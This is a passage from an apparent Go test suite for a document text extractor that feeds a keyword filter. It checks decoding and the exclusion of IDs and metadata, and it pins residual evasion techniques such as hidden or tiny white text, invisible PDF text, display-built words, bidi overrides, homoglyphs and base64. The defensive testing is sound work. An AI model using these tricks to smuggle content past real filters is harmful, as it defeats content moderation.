		if !o.hasSeg("a b") {
			t.Errorf("the character made a boundary: %q", o.segs())
		}
	})
}

// K34 (v2 §4; §6): escaped text is decoded into the form.
func TestEscapedTextIsDecodedIntoFull(t *testing.T) {
	o := okFull(t, "xlsx", xlsx(`<row r="1"><c r="A1" t="inlineStr"><is><t>_x004A_2BLOCK</t></is></c><c r="B1" t="inlineStr"><is><t>_x005F_x004A_</t></is></c></row>`, xo{sst: `<si><t>_x004a_2BLOCK</t></si>`}))
	if !o.hasSeg("J2BLOCK") || !o.has("_x004A_") {
		t.Errorf("xlsx %q", o.segs())
	}
	d := okFull(t, "docx", docx(para(`<w:r><w:sym w:font="Symbol" w:char="F04A"/></w:r>`+run1("2BLOCK")+`<w:r><w:t>&#74;2&amp;#66;</w:t></w:r>`), nil))
	if !d.has("J2BLOCK") || !d.has("J2&#66;") {
		t.Errorf("docx %q", d.segs())
	}
	m := okFull(t, "md", []byte("&#74;2BL&#x4F;CK &amp; &lt;b&gt;\n&#10;second\n"))
	if !m.hasSeg("J2BLOCK & <b>") || !m.hasSeg("second") {
		t.Errorf("md %q", m.segs())
	}
}

// K35 (v2 §4; §6): ids, coordinates, creation ids, user ids and bookmark names are not in the form.
func TestIdsCoordinatesAndUserIdsAreNotInFull(t *testing.T) {
	body := `<w:bookmarkStart w:id="0" w:name="_Toc185402761"/><w:p w14:paraId="13800138000" w14:textId="77777777" w:rsidR="00A1B2C3" xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml">` +
		`<w:r><w:t>正文</w:t></w:r></w:p><w:bookmarkEnd w:id="0"/>` +
		para(`<w:r><w:drawing><wp:inline distT="0" distB="0" distL="0" distR="0"><wp:extent cx="1380013800" cy="5731510"/><wp:docPr id="13800138000" name="图"/></wp:inline></w:drawing></w:r>`) +
		para(fieldRuns("instrText", `PAGEREF _Toc185402761 \h`)) + `<w:ins w:id="5" w:author="作者" w:date="2024-05-06T07:08:09Z"><w:r><w:t>改</w:t></w:r></w:ins>`
	people := kv{"word/people.xml", xmlH + `<w15:people ` + nsDoc + `><w15:person w15:author="张三"><w15:presenceInfo w15:providerId="Windows Live" w15:userId="zhang@example.com"/></w15:person><w15:person w15:author="李四"><w15:presenceInfo w15:providerId="AD" w15:userId="S::lisi@example.com::0123-4567-89ab"/></w15:person></w15:people>`}
	props := kv{"customXml/itemProps1.xml", xmlH + `<ds:datastoreItem xmlns:ds="http://schemas.openxmlformats.org/officeDocument/2006/customXml" ds:itemID="{13800138000-0000}"/>`}
	settings := kv{"word/settings.xml", xmlH + `<w:settings ` + nsDoc + `><w:docVars><w:docVar w:name="secret" w:val="13800138000"/></w:docVars><w:rsids><w:rsidRoot w:val="00112233"/></w:rsids></w:settings>`}
	o := okFull(t, "docx", docx(body, nil, people, props, settings))
	for _, bad := range []string{"13800138000", "_Toc185402761", "zhang@example.com", "lisi@example.com", "Windows Live", "00A1B2C3", "2024-05-06", "PAGEREF", "1380013800", "5731510"} {
		if strings.Contains(o.Full, bad) {
			t.Errorf("%q is in the form", bad)
		}
	}
	for _, w := range []string{"正文", "张三", "李四", "作者"} {
		if !o.has(w) {
			t.Errorf("%q is missing", w)
		}
	}
	p := okFull(t, "pptx", pptx(`<p:sp><p:nvSpPr><p:cNvPr id="13800138000" name="x"><a:extLst><a:ext uri="{FF2B5EF4-FFF2-40B4-BE49-F238E27FC236}"><a16:creationId xmlns:a16="http://schemas.microsoft.com/office/drawing/2014/main" id="{6F1B6B0A-0000-4000-8000-0123456789AB}"/></a:ext></a:extLst></p:cNvPr></p:nvSpPr><p:spPr><a:xfrm><a:off x="1380013800" y="2"/></a:xfrm></p:spPr></p:sp><p:extLst><p:ext uri="{BB962C8B-B14F-4D97-AF65-F5344CB8AC3E}"><p14:creationId xmlns:p14="http://schemas.microsoft.com/office/powerpoint/2010/main" val="3801380013"/></p:ext></p:extLst>`, nil))
	for _, bad := range []string{"13800138000", "6F1B6B0A", "3801380013", "1380013800"} {
		if strings.Contains(p.Full, bad) {
			t.Errorf("pptx: %q is in the form", bad)
		}
	}
}

// R1 (v2 §6, §10 "有意隐藏"): a word completed by hiding its middle is delivered; the hidden text is in the form, so
// the visible parts and the hidden middle are one segment. This pins what is documented as a residual risk.
func TestResidualAWordCompletedByHidingItsMiddleIsDelivered(t *testing.T) {
	o := okFull(t, "docx", docx(para(run1("J2BL"), `<w:r><w:rPr><w:vanish/></w:rPr><w:t>x</w:t></w:r>`, run1("OCK"))+para(`<w:r><w:rPr><w:color w:val="FFFFFF"/><w:sz w:val="2"/></w:rPr><w:t>J2BLOCK</w:t></w:r>`), nil))
	if !o.hasSeg("J2BLxOCK") || !o.hasSeg("J2BLOCK") {
		t.Errorf("%q", o.segs())
	}
	pdf := okFull(t, "pdf", pdfSimple(pdfOpt{content: "BT /F1 12 Tf 72 700 Td 3 Tr (J2BLOCK) Tj ET"}))
	if !pdf.hasSeg("J2BLOCK") {
		t.Errorf("an invisible PDF text (Tr 3) is delivered and is in the form: %q", pdf.segs())
	}
}

// R2 (v2 §6, §10 "显示时拼字"): text built when displayed is delivered; the form has the literals, never the result.
func TestResidualDisplayBuiltTextIsDelivered(t *testing.T) {
	x := okFull(t, "xlsx", xlsx(fcell("A1", `"J2BL"&"OCK"`), xo{extras: []kv{{"xl/styles.xml", xmlH + `<styleSheet ` + nsX + `><numFmts count="1"><numFmt numFmtId="170" formatCode="@&quot;OCK&quot;"/></numFmts></styleSheet>`}}}))
	if !x.hasSeg("J2BL") || strings.Contains(x.Full, "J2BLOCK") {
		t.Errorf("xlsx %q", x.segs())
	}
	d := okFull(t, "docx", docx(para(fieldRuns("instrText", `QUOTE "J2BLOCK" \* Upper`))+para(`<w:r><w:rPr><w:caps/></w:rPr><w:t>j2block</w:t></w:r>`)+para(fieldRuns("instrText", `SYMBOL 74 \f "Arial"`)), nil))
	if !d.hasSeg("j2block") || d.has("J2BLOCK") || d.has("QUOTE") {
		t.Errorf("docx %q", d.segs())
	}
	numbering := kv{"word/numbering.xml", xmlH + `<w:numbering ` + nsDoc + `><w:abstractNum w:abstractNumId="0"><w:lvl w:ilvl="0"><w:lvlText w:val="J2BLOCK"/></w:lvl></w:abstractNum></w:numbering>`}
	if !okFull(t, "docx", docx(para(run1("x")), nil, numbering)).hasSeg("J2BLOCK") {
		t.Error("a numbering label is a text-bearing attribute (v2 §4) and is in the form")
	}
	p := okFull(t, "pptx", pptx(`<p:sp><p:txBody><a:p><a:r><a:rPr cap="all"/><a:t>j2block</a:t></a:r></a:p></p:txBody></p:sp>`, nil))
	if !p.hasSeg("j2block") {
		t.Errorf("pptx %q", p.segs())
	}
}

// R3 (v2 §6, §10 "版面拼字"): words built by layout are delivered; the form is in content-stream order.
func TestResidualLayoutBuiltTextIsDelivered(t *testing.T) {
	c := "BT /F1 12 Tf 150 700 Td (OCK) Tj ET\nBT /F1 12 Tf 72 700 Td (J2BL) Tj ET"
	p := okFull(t, "pdf", pdfSimple(pdfOpt{content: c}))
	if strings.Contains(p.Full, "J2BLOCK") || !p.has("OCK") || !p.has("J2BL") {
		t.Errorf("pdf %q", p.segs())
	}
	x := okFull(t, "pptx", pptx(shape(2, "a", "J2BL")+shape(3, "b", "OCK"), nil))
	if x.has("J2BLOCK") || !x.hasSeg("J2BL") || !x.hasSeg("OCK") {
		t.Errorf("pptx %q", x.segs())
	}
}

// R4 (v2 §6, §10 "字形与看不见的绘制"): glyph tricks and appearance streams are delivered; the glyph text is what
// pypdf maps, the appearance stream's text is not in the form.
func TestResidualGlyphAndAppearanceTextIsDelivered(t *testing.T) {
	ap := pdfStream("/Type /XObject /Subtype /Form /BBox [0 0 100 20] /Resources << /Font << /F1 5 0 R >> >>", "BT /F1 12 Tf 2 5 Td (J2BLOCK) Tj ET")
	p := okFull(t, "pdf", pdfSimple(pdfOpt{page: "/Annots [7 0 R]", extra: map[int]string{7: "<< /Type /Annot /Subtype /Stamp /Rect [0 0 100 20] /AP << /N 8 0 R >> >>", 8: ap}}))
	if p.has("J2BLOCK") {
		t.Errorf("an appearance stream's text is in the form: %q", p.segs())
	}
	d := okFull(t, "pdf", pdfSimple(pdfOpt{fontExtra: "/Differences [65 /J]", content: textContent("AAA")}))
	_ = d
	t3 := pdfSimple(pdfOpt{content: textContent("xyz"), extra: map[int]string{5: "<< /Type /Font /Subtype /Type3 /FontBBox [0 0 1 1] /FontMatrix [1 0 0 1 0 0] /CharProcs << >> /Encoding << /Type /Encoding /Differences [120 /J] >> /FirstChar 120 /LastChar 122 /Widths [1 1 1] >>"}})
	okFull(t, "pdf", t3)
}

// R5 (v2 §6, §10): a bidirectional control in content is delivered and is in the form as written.
func TestResidualBidiInContentIsDelivered(t *testing.T) {
	o := okFull(t, "docx", docx(para(run1("\u202eKCOLB2J\u202c")), nil))
	if !o.hasSeg("\u202eKCOLB2J\u202c") {
		t.Errorf("%q", o.segs())
	}
}

// R6 (v2 §6, §10): lookalikes and another reading of the text are delivered.
func TestResidualAlternateReadingsAndLookalikesAreDelivered(t *testing.T) {
	for _, w := range []string{"Ј2ВLОСК", "SjJCTE9DSw==", "4a32424c4f434b", "J 2 B L O C K"} {
		o := okFull(t, "md", []byte(w+"\n"))
		if !o.hasSeg(w) {
			t.Errorf("%q: %q", w, o.segs())
		}
	}
}
